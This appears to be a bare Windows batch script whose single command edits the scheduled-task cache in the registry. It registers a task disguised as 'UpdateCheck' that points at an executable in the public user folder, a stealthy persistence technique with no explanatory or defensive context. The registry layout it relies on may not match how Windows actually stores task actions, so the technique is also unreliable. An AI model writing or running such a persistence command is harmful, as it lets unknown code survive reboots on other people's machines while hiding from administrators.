@echo off
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\UpdateCheck" /v Actions /t REG_SZ /d "C:\Users\Public\svc.exe" /f
